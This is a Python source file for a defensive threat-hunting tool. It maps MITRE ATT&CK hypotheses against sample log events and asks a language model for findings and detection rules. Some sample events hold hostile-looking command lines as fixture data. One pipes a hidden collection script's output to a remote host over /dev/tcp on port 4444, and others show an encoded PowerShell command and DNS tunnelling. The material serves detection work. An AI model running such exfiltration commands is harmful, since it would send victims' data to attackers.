"""
HuntOps: Structured Threat Hunting & Pattern Analysis Framework
===============================================================
Hypothesis-driven threat hunting mapped to MITRE ATT&CK.
Analyzes event patterns across log sources, surfaces IOC clusters,
and generates hunting mission reports with detection use case recommendations.

Author : Krutika Jagdale
License: MIT
"""

import os
import json
import time
import argparse
from datetime import datetime
from typing import Optional
import anthropic

# ─────────────────────────────────────────────────────────────────────────────
# MITRE ATT&CK hunting hypotheses — 15 techniques
# ─────────────────────────────────────────────────────────────────────────────
HUNT_HYPOTHESES = [
    {
        "id": "H001",
        "technique_id": "T1071",
        "technique_name": "Application Layer Protocol Abuse",
        "hypothesis": "Adversaries may be using DNS, HTTP, or HTTPS to exfiltrate data or communicate with C2 infrastructure.",
        "hunt_focus": "DNS query volume spikes, unusual subdomain patterns, beaconing intervals in HTTP traffic",
        "data_sources": ["DNS logs", "Proxy logs", "Firewall logs"]
    },
    {
        "id": "H002",
        "technique_id": "T1078",
        "technique_name": "Valid Accounts",
        "hypothesis": "Compromised credentials may be used to access systems from unusual locations or at unusual times.",
        "hunt_focus": "Login anomalies, impossible travel, off-hours authentication, new device logins",
        "data_sources": ["Authentication logs", "VPN logs", "Cloud IAM logs"]
    },
    {
        "id": "H003",
        "technique_id": "T1059",
        "technique_name": "Command and Scripting Interpreter",
        "hypothesis": "Attackers may execute malicious scripts via PowerShell, Bash, or Python to avoid detection.",
        "hunt_focus": "Encoded command-line arguments, unusual parent-child process relationships, LOLBins usage",
        "data_sources": ["EDR logs", "Windows Event Logs (4688)", "Sysmon"]
    },
    {
        "id": "H004",
        "technique_id": "T1110",
        "technique_name": "Brute Force",
        "hypothesis": "Credential stuffing or password spraying may be targeting admin accounts or VPN gateways.",
        "hunt_focus": "High-frequency failed logins, distributed source IPs, common username enumeration patterns",
        "data_sources": ["Authentication logs", "Firewall logs", "SIEM offenses"]
    },
    {
        "id": "H005",
        "technique_id": "T1021",
        "technique_name": "Remote Services",
        "hypothesis": "Lateral movement may be occurring via RDP, SSH, or WinRM across internal segments.",
        "hunt_focus": "Unusual RDP/SSH source-destination pairs, new service account remote sessions, off-hours remote access",
        "data_sources": ["Network flow logs", "Windows Event Logs (4624)", "EDR"]
    },
    {
        "id": "H006",
        "technique_id": "T1548",
        "technique_name": "Privilege Escalation",
        "hypothesis": "Attackers may attempt to escalate privileges via sudo abuse, token impersonation, or SUID binaries.",
        "hunt_focus": "Sudo commands from non-admin users, token manipulation events, unexpected privilege changes",
        "data_sources": ["Linux audit logs", "Windows Event Logs (4672, 4673)", "EDR"]
    },
    {
        "id": "H007",
        "technique_id": "T1048",
        "technique_name": "Exfiltration Over Alternative Protocol",
        "hypothesis": "Data may be exfiltrated via DNS tunneling, ICMP, or non-standard ports.",
        "hunt_focus": "High DNS query rates per host, large DNS response payloads, ICMP payload anomalies",
        "data_sources": ["DNS logs", "Network flow logs", "Firewall logs"]
    },
    {
        "id": "H008",
        "technique_id": "T1053",
        "technique_name": "Scheduled Task / Job",
        "hypothesis": "Persistence may be established via malicious scheduled tasks or cron jobs.",
        "hunt_focus": "New scheduled tasks created by non-admin users, tasks pointing to temp directories, tasks with encoded commands",
        "data_sources": ["Windows Event Logs (4698)", "Linux cron logs", "EDR"]
    },
    {
        "id": "H009",
        "technique_id": "T1190",
        "technique_name": "Exploit Public-Facing Application",
        "hypothesis": "Internet-facing applications may be targeted via known CVEs or zero-day exploits.",
        "hunt_focus": "Web application error spikes, unusual POST body sizes, SQLi/XSS patterns in request logs",
        "data_sources": ["WAF logs", "Web server logs", "Vulnerability scanner results"]
    },
    {
        "id": "H010",
        "technique_id": "T1036",
        "technique_name": "Masquerading",
        "hypothesis": "Malware may masquerade as legitimate system processes to evade detection.",
        "hunt_focus": "Processes running from unusual paths, mismatched process name/hash, svchost spawned outside system32",
        "data_sources": ["EDR logs", "Sysmon (Event ID 1)", "Windows Event Logs"]
    },
    {
        "id": "H011",
        "technique_id": "T1566",
        "technique_name": "Phishing",
        "hypothesis": "Phishing emails may have delivered malicious attachments or links leading to initial access.",
        "hunt_focus": "Email with executable attachments, Office macro execution, links to newly registered domains",
        "data_sources": ["Email gateway logs", "EDR", "Proxy logs"]
    },
    {
        "id": "H012",
        "technique_id": "T1552",
        "technique_name": "Unsecured Credentials",
        "hypothesis": "Credentials may be stored in plaintext in scripts, config files, or environment variables.",
        "hunt_focus": "File access to known credential stores, registry reads of LSA secrets, process memory dumps",
        "data_sources": ["File integrity monitoring", "EDR", "Windows Event Logs (4663)"]
    },
    {
        "id": "H013",
        "technique_id": "T1530",
        "technique_name": "Data from Cloud Storage",
        "hypothesis": "Attackers may access cloud storage buckets with misconfigured permissions to stage or exfiltrate data.",
        "hunt_focus": "Unauthenticated S3/GCS/Azure Blob access, bulk downloads, cross-account access anomalies",
        "data_sources": ["AWS CloudTrail", "GCP Audit Logs", "Azure Monitor"]
    },
    {
        "id": "H014",
        "technique_id": "T1055",
        "technique_name": "Process Injection",
        "hypothesis": "Attackers may inject malicious code into legitimate processes to evade endpoint detection.",
        "hunt_focus": "Remote thread creation, suspicious DLL loads, unusual memory write operations across process boundaries",
        "data_sources": ["Sysmon (Event ID 8, 10)", "EDR", "Windows Event Logs"]
    },
    {
        "id": "H015",
        "technique_id": "T1602",
        "technique_name": "Data from Configuration Repository",
        "hypothesis": "Adversaries may target network device configuration repositories to extract credentials or topology data.",
        "hunt_focus": "SNMP enumeration, TFTP transfers from network devices, unusual access to config management systems",
        "data_sources": ["Network device logs", "SNMP traps", "Configuration management logs"]
    },
]


# ─────────────────────────────────────────────────────────────────────────────
# Sample log events for demonstration
# ─────────────────────────────────────────────────────────────────────────────
SAMPLE_EVENTS = [
    {
        "event_id": "E001",
        "timestamp": "2026-01-15T02:14:33Z",
        "source_ip": "10.0.0.45",
        "dest_ip": "203.0.113.99",
        "user": "svc_backup",
        "process": "powershell.exe",
        "command_line": "powershell -enc JABjAGwAaQBlAG4AdA...",
        "event_type": "process_creation",
        "source": "EDR"
    },
    {
        "event_id": "E002",
        "timestamp": "2026-01-15T02:15:01Z",
        "source_ip": "10.0.0.45",
        "dest_ip": "8.8.8.8",
        "user": "svc_backup",
        "query": "a1b2c3d4.malicious-tunnel.com",
        "query_count": 847,
        "bytes_out": 2400000,
        "event_type": "dns_query",
        "source": "DNS logs"
    },
    {
        "event_id": "E003",
        "timestamp": "2026-01-15T03:22:18Z",
        "source_ip": "198.51.100.77",
        "dest_ip": "192.168.1.10",
        "user": "admin",
        "failed_attempts": 1240,
        "target_accounts": ["admin", "administrator", "svc_admin", "root"],
        "event_type": "brute_force",
        "source": "Firewall logs"
    },
    {
        "event_id": "E004",
        "timestamp": "2026-01-15T08:05:44Z",
        "source_ip": "192.168.1.20",
        "dest_ip": "192.168.1.55",
        "user": "analyst_02",
        "process": "mstsc.exe",
        "event_type": "rdp_connection",
        "source": "Network flow"
    },
    {
        "event_id": "E005",
        "timestamp": "2026-01-15T04:11:09Z",
        "source_ip": "10.0.1.33",
        "dest_ip": "s3.amazonaws.com",
        "user": "unknown_principal",
        "bucket": "prod-data-backup-2026",
        "operation": "GetObject",
        "objects_accessed": 3400,
        "event_type": "cloud_storage_access",
        "source": "AWS CloudTrail"
    },
    {
        "event_id": "E006",
        "timestamp": "2026-01-15T09:30:00Z",
        "source_ip": "192.168.1.88",
        "user": "dev_user_01",
        "process": "python3",
        "parent_process": "bash",
        "command_line": "python3 /tmp/.hidden/collect.py --output /dev/tcp/203.0.113.5/4444",
        "event_type": "process_creation",
        "source": "EDR"
    },
    {
        "event_id": "E007",
        "timestamp": "2026-01-15T10:15:22Z",
        "source_ip": "192.168.2.10",
        "user": "manager_01",
        "query": "How do I reset my password?",
        "event_type": "normal_activity",
        "source": "Internal assistant"
    },
]


# ─────────────────────────────────────────────────────────────────────────────
# Core hunting agent
# ─────────────────────────────────────────────────────────────────────────────
class HuntOpsAgent:
    """LLM-powered threat hunting agent that correlates events against
    ATT&CK-mapped hypotheses and generates detection use case recommendations."""

    def __init__(self, model: str = "claude-opus-4-5"):
        self.client = anthropic.Anthropic(api_key=os.environ.get("ANTHROPIC_API_KEY"))
        self.model = model
        self.hunt_results: list[dict] = []

    def _build_hunt_prompt(self, hypothesis: dict, events: list[dict]) -> str:
        events_str = json.dumps(events, indent=2)
        return f"""You are a senior threat hunter at a global technology company.

You are running a structured threat hunting mission based on the following hypothesis:

Hunt ID        : {hypothesis['id']}
MITRE Technique: {hypothesis['technique_id']} — {hypothesis['technique_name']}
Hypothesis     : {hypothesis['hypothesis']}
Hunt Focus     : {hypothesis['hunt_focus']}
Data Sources   : {', '.join(hypothesis['data_sources'])}

Analyze the following log events for evidence supporting or refuting this hypothesis:

{events_str}

Respond ONLY with a JSON object (no markdown, no preamble) in this exact format:
{{
  "hunt_id": "{hypothesis['id']}",
  "technique_id": "{hypothesis['technique_id']}",
  "technique_name": "{hypothesis['technique_name']}",
  "hypothesis_confirmed": true or false,
  "confidence": "high" | "medium" | "low",
  "matching_events": ["<event_id>", ...],
  "ioc_clusters": ["<pattern or IOC observed>", ...],
  "risk_level": "critical" | "high" | "medium" | "low" | "none",
  "finding_summary": "<2-3 sentence summary of what was found>",
  "detection_use_case": "<plain-English detection rule to catch this going forward>",
  "sigma_condition": "<Sigma-style condition field, e.g.: selection and not filter>",
  "recommended_actions": ["<action 1>", "<action 2>"]
}}"""

    def run_hunt(self, hypothesis: dict, events: list[dict]) -> dict:
        """Run a single hunting mission against the provided events."""
        print(f"  [{hypothesis['id']}] Hunting: {hypothesis['technique_name']} ... ", end="", flush=True)
        try:
            response = self.client.messages.create(
                model=self.model,
                max_tokens=700,
                messages=[{"role": "user", "content": self._build_hunt_prompt(hypothesis, events)}]
            )
            raw = response.content[0].text.strip()
            if raw.startswith("```"):
                raw = raw.split("```")[1]
                if raw.startswith("json"):
                    raw = raw[4:]
            result = json.loads(raw)
            status = "✓ CONFIRMED" if result.get("hypothesis_confirmed") else "✗ not confirmed"
            risk = f"[{result.get('risk_level','?').upper()}]" if result.get("hypothesis_confirmed") else ""
            print(f"{status} {risk}")
            return result
        except Exception as e:
            print(f"[ERROR] {e}")
            return {
                "hunt_id": hypothesis["id"],
                "technique_id": hypothesis["technique_id"],
                "hypothesis_confirmed": False,
                "error": str(e)
            }

    def run_all_hunts(self, events: list[dict], hypotheses: list[dict], delay: float = 0.5) -> list[dict]:
        """Run all hunting missions against the event dataset."""
        self.hunt_results = []
        for hyp in hypotheses:
            result = self.run_hunt(hyp, events)
            self.hunt_results.append(result)
            time.sleep(delay)
        return self.hunt_results

    def generate_new_use_cases(self) -> str:
        """Ask the LLM to synthesize confirmed findings into new detection use cases."""
        confirmed = [r for r in self.hunt_results if r.get("hypothesis_confirmed")]
        if not confirmed:
            return "No confirmed hypotheses — no new detection use cases generated."

        summary = json.dumps(confirmed, indent=2)
        prompt = f"""You are a detection engineer. Based on these confirmed threat hunting findings, write 3-5 new detection use cases ready for SIEM implementation.

Confirmed Findings:
{summary}

Format each use case as:
Use Case N: <title>
  Description : <what this detects>
  Data Source : <log source needed>
  Condition   : <detection logic>
  Severity    : <critical/high/medium/low>
  MITRE       : <T-ID — technique name>
  False Pos.  : <how to reduce false positives>
  Response    : <immediate action>
"""
        response = self.client.messages.create(
            model=self.model,
            max_tokens=900,
            messages=[{"role": "user", "content": prompt}]
        )
        return response.content[0].text.strip()


# ─────────────────────────────────────────────────────────────────────────────
# Report generator
# ─────────────────────────────────────────────────────────────────────────────
def generate_report(results: list[dict], use_cases: str, output_path: str, mission_name: str):
    """Write a structured threat hunting mission report."""
    now = datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")
    confirmed = [r for r in results if r.get("hypothesis_confirmed")]
    risk_counts = {}
    for r in confirmed:
        lvl = r.get("risk_level", "unknown")
        risk_counts[lvl] = risk_counts.get(lvl, 0) + 1

    lines = [
        "=" * 70,
        "  HuntOps — Threat Hunting Mission Report",
        f"  Mission    : {mission_name}",
        f"  Generated  : {now}",
        f"  Hypotheses tested  : {len(results)}",
        f"  Hypotheses confirmed: {len(confirmed)}",
        "=" * 70,
        "",
        "RISK SUMMARY",
        "-" * 40,
    ]
    for level in ["critical", "high", "medium", "low", "none"]:
        if level in risk_counts:
            lines.append(f"  {level.upper():<12}: {risk_counts[level]}")

    lines += ["", "CONFIRMED FINDINGS", "-" * 40]
    for r in results:
        if not r.get("hypothesis_confirmed"):
            continue
        lines += [
            f"\n  [{r.get('risk_level','?').upper()}] {r.get('hunt_id')} | {r.get('technique_id')} — {r.get('technique_name','')}",
            f"  Confidence   : {r.get('confidence','')}",
            f"  Matched Events: {', '.join(r.get('matching_events', []))}",
            f"  IOC Clusters  : {'; '.join(r.get('ioc_clusters', []))}",
            f"  Finding       : {r.get('finding_summary','')}",
            f"  Detection Rule: {r.get('detection_use_case','')}",
            f"  Sigma         : {r.get('sigma_condition','')}",
            f"  Actions       : {' | '.join(r.get('recommended_actions', []))}",
        ]

    lines += ["", "", "NEW DETECTION USE CASES", "-" * 40, "", use_cases, "", "=" * 70]

    with open(output_path, "w") as fh:
        fh.write("\n".join(lines))
    print(f"\n  Report saved → {output_path}")


# ─────────────────────────────────────────────────────────────────────────────
# CLI entry point
# ─────────────────────────────────────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(
        description="HuntOps: Structured Threat Hunting & Pattern Analysis Framework"
    )
    parser.add_argument(
        "--events", "-e",
        help="Path to JSON file of log events (uses built-in samples if omitted)"
    )
    parser.add_argument(
        "--hypotheses", "-y",
        help="Path to JSON file of custom hypotheses (uses built-in ATT&CK set if omitted)"
    )
    parser.add_argument(
        "--mission", "-m",
        default="Hunt Mission Alpha",
        help="Name for this hunting mission"
    )
    parser.add_argument(
        "--output", "-o",
        default=f"huntops_report_{datetime.utcnow().strftime('%Y%m%d_%H%M%S')}.txt",
        help="Output report file path"
    )
    parser.add_argument(
        "--model",
        default="claude-opus-4-5",
        help="Anthropic model to use"
    )
    parser.add_argument(
        "--json-out", "-j",
        help="Also save raw findings as JSON"
    )
    parser.add_argument(
        "--techniques", "-t",
        nargs="+",
        help="Run only specific hypotheses by ID (e.g. H001 H003 H007)"
    )
    args = parser.parse_args()

    print("\n" + "=" * 60)
    print("  HuntOps: Threat Hunting & Pattern Analysis Framework")
    print("  Author: Krutika Jagdale")
    print("=" * 60)

    # Load events
    if args.events:
        with open(args.events) as f:
            events = json.load(f)
        print(f"\n  Loaded {len(events)} events from {args.events}")
    else:
        events = SAMPLE_EVENTS
        print(f"\n  Using {len(events)} built-in sample events")

    # Load hypotheses
    if args.hypotheses:
        with open(args.hypotheses) as f:
            hypotheses = json.load(f)
    else:
        hypotheses = HUNT_HYPOTHESES

    # Filter by technique ID if specified
    if args.techniques:
        hypotheses = [h for h in hypotheses if h["id"] in args.techniques]
        print(f"  Filtering to {len(hypotheses)} hypotheses: {', '.join(args.techniques)}")
    else:
        print(f"  Running {len(hypotheses)} ATT&CK-mapped hypotheses")

    # Run hunts
    print(f"\n  Starting mission: {args.mission}\n")
    agent = HuntOpsAgent(model=args.model)
    results = agent.run_all_hunts(events, hypotheses)

    # Generate new detection use cases
    print("\n  Synthesizing new detection use cases...")
    use_cases = agent.generate_new_use_cases()

    # Save JSON if requested
    if args.json_out:
        with open(args.json_out, "w") as f:
            json.dump(results, f, indent=2)
        print(f"  Raw results saved → {args.json_out}")

    # Generate report
    generate_report(results, use_cases, args.output, args.mission)

    # Summary
    confirmed = [r for r in results if r.get("hypothesis_confirmed")]
    print(f"\n  Mission complete. {len(confirmed)} of {len(results)} hypotheses confirmed.")
    print("=" * 60 + "\n")


if __name__ == "__main__":
    main()
